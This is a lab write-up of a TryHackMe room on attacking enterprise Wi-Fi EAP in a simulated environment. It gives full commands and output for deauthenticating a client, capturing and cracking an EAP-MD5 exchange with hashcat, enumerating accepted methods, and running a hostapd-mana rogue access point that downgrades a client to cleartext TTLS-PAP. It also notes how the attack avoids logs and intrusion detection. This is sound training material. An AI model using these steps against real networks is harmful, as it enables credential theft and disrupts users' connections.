# <a href="https://tryhackme.com/room/attackingweakandmisconfiguredeap" target="_blank">Attacking Weak and Misconfigured EAP</a>

Read an enterprise login off the air, then defeat EAP-TLS by stealing its CA key.

## Task 1: Introduction 

This room covers 3 attacks on misconfigured EAP access points. 

### Setting up with airmon-ng, iw / iwconfig   

First, I checked the wlan interfaces available on the Lab Machine. Looked for wlan0 for later use with airmon-ng, aerodump-ng, etc., since that's the one I've used in the past when testing my home network with tools like Marauder:  

```bash 
user@ip-10-66-157-163:~$ sudo iw dev
phy#65
	Interface wlan63
#...
#...
phy#3
	Interface wlan1
		ifindex 8
		wdev 0x300000001
		addr 02:00:00:00:01:00
		type managed
		txpower 20.00 dBm
phy#2
	Unnamed/non-netdev interface
		wdev 0x200000002
		addr 42:00:00:00:00:00
		type P2P-device
		txpower 20.00 dBm
	Interface wlan0
		ifindex 7
		wdev 0x200000001
		addr 02:00:00:00:00:00
		type managed
		txpower 20.00 dBm
user@ip-10-66-157-163:~$ 
```

Cleaned up any potential processes that can interfere with monitor mode on our radio interface of wlan0: 

```bash 
user@ip-10-66-157-163:~$ sudo airmon-ng check kill 

Killing these processes:

    PID Name
    524 dhclient
    723 wpa_supplicant
  16401 avahi-daemon
  16406 avahi-daemon
```

Started monitor mode using airmon-ng for the wlan0 interface: 
```bash 
user@ip-10-66-157-163:~$ sudo airmon-ng start wlan0

Found 2 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
  16413 avahi-daemon
  16414 avahi-daemon

PHY	Interface	Driver		Chipset

phy2	wlan0		mac80211_hwsim	Software simulator of 802.11 radio(s) for mac80211
		(mac80211 monitor mode vif enabled for [phy2]wlan0 on [phy2]wlan0mon)
		(mac80211 station mode vif disabled for [phy2]wlan0)
phy3	wlan1		mac80211_hwsim	Software simulator of 802.11 radio(s) for mac80211
phy4	wlan2		mac80211_hwsim	Software simulator of 802.11 radio(s) for mac80211
phy5	wlan3		mac80211_hwsim	Software simulator of 802.11 radio(s) for mac80211
phy6	wlan4		mac80211_hwsim	Software simulator of 802.11 radio(s) for mac80211
phy7	wlan5		mac80211_hwsim	Software simulator of 802.11 radio(s) for mac80211
phy62	wlan60		mac80211_hwsim	Software simulator of 802.11 radio(s) for mac80211
phy64	wlan62		mac80211_hwsim	Software simulator of 802.11 radio(s) for mac80211
phy65	wlan63		mac80211_hwsim	Software simulator of 802.11 radio(s) for mac80211

user@ip-10-66-157-163:~$ 
```
Since the above command complained about two more potential processes that may interfere with monitor mode, I ran "check kill" one more time. I also re-checked if our wlan0 interface is successfully in monitor mode. Confirmed it being "on" via  iwconfig's "wlan0mon  IEEE 802.11  Mode:Monitor  Frequency:2.412 GHz  Tx-Power=20 dBm" and iw's "Interface wlan0mon...type monitor":  

```bash 
user@ip-10-66-157-163:~$ iwconfig
#... 
wlan0mon  IEEE 802.11  Mode:Monitor  Frequency:2.412 GHz  Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Power Management:off

# same check as above iwconfig with the newer iw tool: 
user@ip-10-66-157-163:~$ sudo iw dev     
#... 
phy#2
	Interface wlan0mon
		ifindex 76
		wdev 0x200000002
		addr 02:00:00:00:00:00
		type monitor
		channel 1 (2412 MHz), width: 20 MHz (no HT), center1: 2412 MHz
		txpower 20.00 dBm
```
<br />




## Task 2: Why the EAP Method Decides the Attack 

### EAP-MD5  - Doesn't Build a Tunnel

- runs a challenge and response directly over EAP, without a tunnel, a server certificate or any kind of encryption.
- older method.  


### PEAP and EAP-TTLS  - Builds a Tunnel First 

- place the credential inside a TLS tunnel.  
- attack needs a rogue RADIUS server. Can only obtain credential by becoming the party that the client built its tunnel with. A client will only allow this if it never checks who it is talking to.

### EAP-TLS - No Password, CA instead, Plus Uses a Tunnel 

- client authenticates with a certificate and a private key instead of a password, and the server does the same. 
- Each side proves that it holds a key, and no password is transmitted in either direction.


A RADIUS server can also be configured to accept several methods at the same time. <b>If one device still requires MD5</b>, then the <b>server has to keep accepting MD5</b>, and it will do so <b>for every account on the network</b>. As such, the strongest method that the server offers will not tell us very much, since we can negotiate the weakest method that it accepts.


#### Q: Which EAP method carries the username and password exchange inside a TLS tunnel, requiring an attacker to impersonate the RADIUS server rather than simply capture the traffic?
A: PEAP 

#### Q: Which EAP method authenticates using a certificate and private key, so no password exists in the exchange to capture, crack or relay?
A: EAP-TLS 
<br /><br />



## Task 3: Capturing an EAP MD5 Exchanges 

In this example, CorpNet-Legacy is the network that this organisation kept for the equipment that could not be replaced. 

- In a scan CorpNet-Legacy appears as WPA2 with MGT authentication, the same as the other enterprise networks  
- nothing that we can see from the outside separates it from them. 
- It operates on channel 44 at BSSID F0:9F:CB:3F:BC:27, and a single station is attached to it at 64:32:A8:AD:AB:53.

```bash 
sudo airodump-ng -c 44 --bssid F0:9F:CB:3F:BC:27 -w md5 wlan0mon

05:40:44  Created capture file "md5-01.cap".

 CH 44 ][ Elapsed: 2 mins ][ 2026-12-30 05:43 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 F0:9F:CB:3F:BC:27  -25   0     1500       33    0  44   54   WPA2 CCMP   MGT  CorpNet-Legacy       

 BSSID              STATION            PWR    Rate    Lost   Frames  Notes  Probes

 F0:9F:CB:3F:BC:27  64:32:A8:AD:AB:53  -26    6 - 6      0       77                                  
```
The above command will write every frame from F0:9F:CB:3F:BC:27 on channel 44 to a file beginning with md5

A station will only authenticate when it joins a network. A station that is already associated will not repeat the exchange while our capture is running, so we would have to provoke it. Aireplay-ng can be used to transmit deauthentication frames to a station, and the station will then reconnect and authenticate again.

Then, run the following aireplay-ng command a few times in a new terminal tab (while above "airodump-ng" command kept running): 
```bash 
user@ip-10-67-157-143:~$ sudo aireplay-ng -0 4 -a F0:9F:CB:3F:BC:27 -c 64:32:A8:AD:AB:53 wlan0mon
05:48:19  Waiting for beacon frame (BSSID: F0:9F:CB:3F:BC:27) on channel 44
05:48:19  Sending 64 directed DeAuth (code 7). STMAC: [64:32:A8:AD:AB:53] [ 0| 0 ACKs]
05:48:20  Sending 64 directed DeAuth (code 7). STMAC: [64:32:A8:AD:AB:53] [ 0| 0 ACKs]
05:48:21  Sending 64 directed DeAuth (code 7). STMAC: [64:32:A8:AD:AB:53] [ 0| 0 ACKs]
05:48:21  Sending 64 directed DeAuth (code 7). STMAC: [64:32:A8:AD:AB:53] [ 0| 0 ACKs]
user@ip-10-67-157-143:~$ sudo aireplay-ng -0 4 -a F0:9F:CB:3F:BC:27 -c 64:32:A8:AD:AB:53 wlan0mon
05:48:23  Waiting for beacon frame (BSSID: F0:9F:CB:3F:BC:27) on channel 44
05:48:24  Sending 64 directed DeAuth (code 7). STMAC: [64:32:A8:AD:AB:53] [ 0| 0 ACKs]
05:48:24  Sending 64 directed DeAuth (code 7). STMAC: [64:32:A8:AD:AB:53] [ 0| 0 ACKs]
05:48:25  Sending 64 directed DeAuth (code 7). STMAC: [64:32:A8:AD:AB:53] [ 0| 0 ACKs]
05:48:25  Sending 64 directed DeAuth (code 7). STMAC: [64:32:A8:AD:AB:53] [ 0| 0 ACKs]
```


Stopped the airodump-ng capture (Ctrl+C) above, then ran the md5-02.cap file airodump-ng captures thru tshark:  
```bash 
sudo tshark -r md5-02.cap -Y eap -T fields -e wlan.sa -e eap.code -e eap.type -e eap.identity
#...
#wlan.sa            eap.code  eap.type  eap.identity
f0:9f:cb:3f:bc:27	1	      1	        
64:32:a8:ad:ab:53	2	      1	        WORKGROUP\administrator
f0:9f:cb:3f:bc:27	1	      4	        
64:32:a8:ad:ab:53	2	      4	            
f0:9f:cb:3f:bc:27	3		            
f0:9f:cb:3f:bc:27	1	      1	        
64:32:a8:ad:ab:53	2	      1	        WORKGROUP\administrator
f0:9f:cb:3f:bc:27	1	      4	
64:32:a8:ad:ab:53	2	      4	
f0:9f:cb:3f:bc:27	3	
#...
```
In the above output, 
- eap.code field is 1 for a request and 2 for a response 
- rows transmitted by f0:9f:cb:3f:bc:27 are the network asking 
- rows transmitted by 64:32:a8:ad:ab:53 are the station answering. 
- eap.type field names the method inside the frame, and it is 1 for Identity and 4 for MD5-Challenge. Finally, the row with code 3 is the success message, and it confirms that the network accepted the answer.

"<b>WORKGROUP\administrator</b>"

- The second row carries the station's identity, which is WORKGROUP\administrator. EAP-MD5 runs its challenge and response directly over EAP with no tunnel around it, so this value is sent in plain text and any capture of the exchange will show it. Under PEAP the same value would be an anonymous placeholder, or it would be hidden inside TLS entirely. Here we can simply read the account name off the capture. 
- That gives us one part of the credential, and we would still need the password that goes with it.

```bash 
sudo tshark -r md5-02.cap -Y 'eap.type==4' -T fields -e eap.code -e eap.id -e eap.md5.value
#...
#eap.code   eap.id   eap.md5.value
1	        69	    de6df2e603d618e006a981ecadb0fc3c
2	        69	    9f92e260cde262cba19632be1ce04191
1	        201	    87b2bd62c5ec84065d9e20af3f05b913
2	        201	    ffc922a0802431eca350c17e14a87721
1	        225	    7515db9e3627b538964c9524499ef915
2	        225	    bfcfd97d295f1490feb9fe82dfcf686a
#...
```

These rows are read in pairs by identifier (eap.id). 

For identifier 69 the network transmitted 
- the challenge de6d...fc3c, 
- and the station answered with 9f92...4191. 

Each deauthentication produced another complete pair, and four of them appear above. 
Any one pair is sufficient for the next task.

This task did not require a rogue access point, a certificate, or an impersonated RADIUS server. The only frames that we transmitted in this task were deauthentication frames, and these can be sent by any station in range.

To recover the password in the next Task, we'll need: 
- the pair's identifier (89)
- the challenge (de6d...fc3c) 
- the response (9f92...4191).



#### Q: What eap.type value identifies an MD5-Challenge frame?
A: 4

#### Q: Which domain account is authenticating to CorpNet-Legacy, as read directly from the capture? 
A: WORKGROUP\administrator  
<br /><br />



## Task 4: Cracking the MD5 Challenge and Response 


The MD5 hash is created via this combo: 

```MD5(id || password || challenge)``` 

In Task 3 above, we captured two of these values over the air: 

- id 
- challenge 

The third can be ran through a wordlist in an attempt to brute force its values. 


### Assembling the Hashlines 

Hashcat can be used to crack this construction under mode 4800. This mode is labelled as iSCSI CHAP authentication.

Each line that we provide to this mode holds three fields separated by colons. These fields are 

- [the response]:[the challenge]:[the identifier]

```bash 
# [the response]:[the challenge]:[the identifier] 
user@debian-thm:~$ cat > md5.hashes <<EOF
9f92e260cde262cba19632be1ce04191:de6df2e603d618e006a981ecadb0fc3c:45
ffc922a0802431eca350c17e14a87721:87b2bd62c5ec84065d9e20af3f05b913:c9
bfcfd97d295f1490feb9fe82dfcf686a:7515db9e3627b538964c9524499ef915:e1
EOF
```

Used CyberChef's "To Base" recipe to convert tshark's decimal identifier values - 69 - to hexadecimal for hashcat - 45, 
for the first exchange. Same deal for decimal 64 to 40 in hexadecimal, 158 to 9e.   
<br /><img src="images/deci-to-hex.png" width="1000" /><br />


Ran the hashcat cracking command against the wifi-passwords.txt word list:  

```bash 
user@debian-thm:~$ hashcat -m 4800 md5.hashes /home/user/wordlists/wifi-passwords.txt
hashcat (v6.0.0) starting...
#... 

Host memory required for this attack: 64 MB

Dictionary cache built:
* Filename..: /home/user/wordlists/wifi-passwords.txt
* Passwords.: 4808
* Bytes.....: 45375
* Keyspace..: 4808
* Runtime...: 0 secs

Approaching final keyspace - workload adjusted.  

ffc922a0802431eca350c17e14a87721:87b2bd62c5ec84065d9e20af3f05b913:c9:p*********
bfcfd97d295f1490feb9fe82dfcf686a:7515db9e3627b538964c9524499ef915:e1:p*********
9f92e260cde262cba19632be1ce04191:de6df2e603d618e006a981ecadb0fc3c:45:p*********
                                                 
Session..........: hashcat
Status...........: Cracked
Hash.Name........: iSCSI CHAP authentication, MD5(CHAP)
Hash.Target......: md5.hashes
Time.Started.....: Wed Dec 30 07:23:50 2026 (0 secs)
Time.Estimated...: Wed Dec 30 07:23:50 2026 (0 secs)
Guess.Base.......: File (/home/user/wordlists/wifi-passwords.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:   178.7 kH/s (0.70ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 3/3 (100.00%) Digests, 3/3 (100.00%) Salts
Progress.........: 14424/14424 (100.00%)
Rejected.........: 0/14424 (0.00%)
Restore.Point....: 4096/4808 (85.19%)
Restore.Sub.#1...: Salt:2 Amplifier:0-1 Iteration:0-1
Candidates.#1....: generator -> u89gh68!6fcv56ed

Started: Wed Dec 30 07:23:45 2026
Stopped: Wed Dec 30 07:23:52 2026

```

As the previous task noted, the deauthentication frames were the only frames that we transmitted, so they are also the only artefacts that we left behind. We never attempted to associate with the target's infrastructure, so no failed authentication from us reached the RADIUS log, and there was no rogue access point for a wireless intrusion detection system to notice. 

On a network where management frames are unprotected, our deauthentication frames would be indistinguishable from the frames that clients send as they roam and drop off.
<br /><br />

#### Q: Which hashcat mode cracks an EAP-MD5 challenge and response?
A: 4800 

#### Q: What is the recovered password for the WORKGROUP\administrator account?
A: p*********
<br /><br />



## Task 5: Enumerating the Accepted EAP Methods 

Provided "CONTOSO\Administrator", a real account in this domain, I ran EAP_buster. This attempts an authentication with each known available RADIUS server auth method and records the ones that the server is willing to begin.

```bash 
#./EAP_buster.sh "${EAP_ESSID}" "${EAP_IDENTITY}" "${WIFI_INTERFACE}"
user@ip-10-67-143-137:~$ sudo /root/tools/EAP_buster/EAP_buster.sh CorpNet 'CONTOSO\Administrator' wlan1

EAP_buster by BlackArrow [https://github.com/blackarrowsec/EAP_buster]
#...

supported      =>  EAP-TLS
supported      =>  EAP-PEAP_MSCHAPv2
supported      =>  EAP-PEAP_TLS
supported      =>  EAP-PEAP_GTC
supported      =>  EAP-PEAP_OTP
supported      =>  EAP-PEAP_MD5-Challenge
supported      =>  EAP-TTLS_EAP-MD5-Challenge
supported      =>  EAP-TTLS_EAP-GTC
supported      =>  EAP-TTLS_EAP-OTP
supported      =>  EAP-TTLS_EAP-MSCHAPv2
supported      =>  EAP-TTLS_EAP-TLS
supported      =>  EAP-TTLS_MSCHAPv2
supported      =>  EAP-TTLS_MSCHAP
supported      =>  EAP-TTLS_PAP
supported      =>  EAP-TTLS_CHAP
supported      =>  EAP-FAST_MSCHAPv2
supported      =>  EAP-FAST_GTC
supported      =>  EAP-FAST_OTP

```



## Task 6: Downgrading to a Cleartext Method 

When a client asks a RADIUS server re: which authentication methods the server accepts, it already assumes the server is genuine (vs a MITM decoy / rogue immpersonator). If an attacker is able to impersonate the RADIUS server,  the client will treat the rogue server as the genuine one, and the rogue server can also choose which authentication method to offer. The rogue server will present the weakest method that the real server accepts instead of the method that the client expected.


### Grabbing an SSID Not Broadcast by Current AP, but Remebered from Previous Use by Client Device 

Devices accumulate saved networks over the years. A phones or laptop that was configured for a network during an office move or at a trade show might keep probing for that SSID long after the access point behind it was switched off.

Used airodump-ng to see what network SSID's are being probed for. The below command returns ones that exist in the device's list of "known" or "remembered" networks: 
```bash 
user@ip-10-65-174-141:~$ sudo airodump-ng -c 44 wlan0mon

 CH 44 ][ Elapsed: 2 mins ][ 2026-12-30 22:57 ][ WPA handshake: F0:9F:C2:71:22:17 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 F0:9F:C2:71:22:1A  -25   0     1292        0    0  44   54e  WPA2 CCMP   MGT  CorpNet                         
 F0:9F:CB:3F:BC:27  -25   0     1292       33    0  44   54   WPA2 CCMP   MGT  CorpNet-Legacy                  
 F0:9F:C2:71:AF:2F  -25   0     1292     7108   34  44   54   WPA3 CCMP   OWE  FreeConnect                     
 F0:9F:C2:71:22:17  -25   0     1292     1850   15  44   54e  WPA2 CCMP   MGT  CorpNet-Secure                  
 F0:9F:C2:7A:33:28  -25   0     1292      449    3  44   54e  WPA2 CCMP   MGT  Branch-Tablets                  
 F0:9F:C2:71:22:15  -25   0     1292      359    0  44   54e  WPA2 CCMP   MGT  CorpNet                         
 F0:9F:C2:71:22:16  -25   0     1292      333    1  44   54e  WPA2 CCMP   MGT  Branch-Office                   
 02:00:00:00:22:00  -28   0     1293        0    0   1   54   OPN              Depot-Guest-Open                
 02:00:00:00:1F:00  -28 100     1293        8    0   1   54   OPN              Depot-Secure                    
 02:00:00:00:24:00  -28   0     1293      104    0   1   54   WPA3 CCMP   OWE  Depot-Guest-Secure              

 BSSID              STATION            PWR    Rate    Lost   Frames  Notes  Probes

 (not associated)   B4:99:BA:6F:F9:45  -49    0 - 6      0       78         Office-WiFi,Jason                   
Quitting...
#...several attempts with not seeing CorpNet-Mobile, 
#... then finally, it showed up: 
user@ip-10-65-174-141:~$ sudo airodump-ng -c 44 wlan0mon


 CH 44 ][ Elapsed: 1 min ][ 2026-12-30 23:02 ][ WPA handshake: F0:9F:C2:71:22:17 

 BSSID              PWR RXQ  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 F0:9F:C2:71:22:1A  -25   0      833        0    0  44   54e  WPA2 CCMP   MGT  CorpNet                         
 F0:9F:CB:3F:BC:27  -25   0      833       18    0  44   54   WPA2 CCMP   MGT  CorpNet-Legacy                  
 02:00:00:00:22:00  -28   0      833        0    0   1   54   OPN              Depot-Guest-Open                
 02:00:00:00:1F:00  -28 100      833        7    0   1   54   OPN              Depot-Secure                    
 02:00:00:00:24:00  -28   0      833       73    0   1   54   WPA3 CCMP   OWE  Depot-Guest-Secure              
 F0:9F:C2:7A:33:28  -25   0      833      249    4  44   54e  WPA2 CCMP   MGT  Branch-Tablets                  
 F0:9F:C2:71:22:15  -25   0      833      239    0  44   54e  WPA2 CCMP   MGT  CorpNet                         
 F0:9F:C2:71:22:16  -25   0      833      169    1  44   54e  WPA2 CCMP   MGT  Branch-Office                   
 F0:9F:C2:71:22:17  -25   0      833     1455   18  44   54e  WPA2 CCMP   MGT  CorpNet-Secure                  
 F0:9F:C2:71:AF:2F  -25   0      833     5627   83  44   54   WPA3 CCMP   OWE  FreeConnect                     

 BSSID              STATION            PWR    Rate    Lost   Frames  Notes  Probes

(not associated)    42:1A:24:D0:00:A9  -49    0 - 6      0       32         CorpNet-Mobile  
Quitting...
user@ip-10-65-174-141:~$ 
```

### Setting Up the Rogue AP 

This room uses <a href="https://github.com/sensepost/hostapd-mana" target="_blank">Hostapd-mana</a> to run a rogue access point that offers an authentication method of our choosing. 

Setting up the configuration file & the cert files it refereces for hostapd-mana: 

```bash 
user@ip-10-65-174-141:~$ mkdir -p /tmp/downgrade && cd /tmp/downgrade
user@ip-10-65-174-141:/tmp/downgrade$ sudo cp /var/thm-wifi-lab/certs/ca.crt /var/thm-wifi-lab/certs/server.crt /var/thm-wifi-lab/certs/server.key .
user@ip-10-65-174-141:/tmp/downgrade$ sudo cp /etc/hostapd-wpe/certs/dh dh.pem
user@ip-10-65-174-141:/tmp/downgrade$ ls
ca.crt  dh.pem  mana.conf  server.crt  server.key
user@ip-10-65-174-141:/tmp/downgrade$ cat mana.conf 
interface=wlan1
ssid=CorpNet-Mobile
channel=44
hw_mode=a
wpa=2
wpa_key_mgmt=WPA-EAP
rsn_pairwise=CCMP
ieee8021x=1
eap_server=1
eap_user_file=/tmp/downgrade/eap_user
ca_cert=/tmp/downgrade/ca.crt
server_cert=/tmp/downgrade/server.crt
private_key=/tmp/downgrade/server.key
dh_file=/tmp/downgrade/dh.pem
mana_wpe=1
mana_credout=/tmp/downgrade/creds.txt
user@ip-10-65-174-141:/tmp/downgrade$ printf '*\tTTLS\n' > eap_user
user@ip-10-65-174-141:/tmp/downgrade$ cat eap_user 
*	TTLS
user@ip-10-65-174-141:/tmp/downgrade$ 
```

The eap_user file here contains a single line with "*" and "TTLS", so the rogue will accept any identity and offer exactly one outer method. 

A client that wants to negotiate PEAP with the real server will not get PEAP as an option here. If the configuration on the device permits it, the client will fall back to TTLS.

Reset the intergface wlan1 to make sure it's "type managed", to mimic normal operation: 
```bash 
user@ip-10-65-174-141:/tmp/downgrade$ sudo ip link set wlan1 down
user@ip-10-65-174-141:/tmp/downgrade$ sudo iw dev wlan1 set type managed 
user@ip-10-65-174-141:/tmp/downgrade$ sudo ip link set wlan1 up
```

Then started the rogue AP using hostapd-mana: 

```bash 
user@ip-10-65-174-141:~$ sudo /root/tools/hostapd-mana/hostapd/hostapd /tmp/downgrade/mana.conf
Configuration file: /tmp/downgrade/mana.conf
MANA: Captured credentials will be written to file '/tmp/downgrade/creds.txt'.
Using interface wlan1 with hwaddr 02:00:00:00:01:00 and ssid "CorpNet-Mobile"
wlan1: interface state UNINITIALIZED->ENABLED
wlan1: AP-ENABLED 

wlan1: STA 42:1a:24:d0:00:a9 IEEE 802.11: authenticated
wlan1: STA 42:1a:24:d0:00:a9 IEEE 802.11: associated (aid 1)
wlan1: CTRL-EVENT-EAP-STARTED 42:1a:24:d0:00:a9
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=1

MANA EAP Identity Phase 0: CONTOSO\anonymous
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=21

MANA EAP Identity Phase 1: CONTOSO\Administrator
MANA EAP TTLS-PAP | CONTOSO\\Administrator:S************@
Segmentation fault

#as mentioned in the Task, running this version of hostapd a second time will result in the errors below: 
user@ip-10-65-174-141:~$ sudo /root/tools/hostapd-mana/hostapd/hostapd /tmp/downgrade/mana.conf
Configuration file: /tmp/downgrade/mana.conf
MANA: Captured credentials will be written to file '/tmp/downgrade/creds.txt'.
Using interface wlan1 with hwaddr 02:00:00:00:01:00 and ssid "CorpNet-Mobile"
Failed to set beacon parameters
Interface initialization failed
wlan1: interface state UNINITIALIZED->DISABLED
wlan1: AP-DISABLED 
wlan1: Unable to setup interface.
wlan1: interface state DISABLED->DISABLED
wlan1: AP-DISABLED 
hostapd_free_hapd_data: Interface wlan1 wasn''t started
nl80211: deinit ifname=wlan1 disabled_11b_rates=0

user@ip-10-65-174-141:~$ cat /tmp/downgrade/creds.txt 
[TTLS-PAP]	CONTOSO\\Administrator:S************@
user@ip-10-65-174-141:~$ 
```
<br />


#### Q: What is the password of the CONTOSO\Administrator account?
A: S*************

#### Q: Which EAP identity does the client send before the tunnel exists?
A: CONTOSO\anonymous























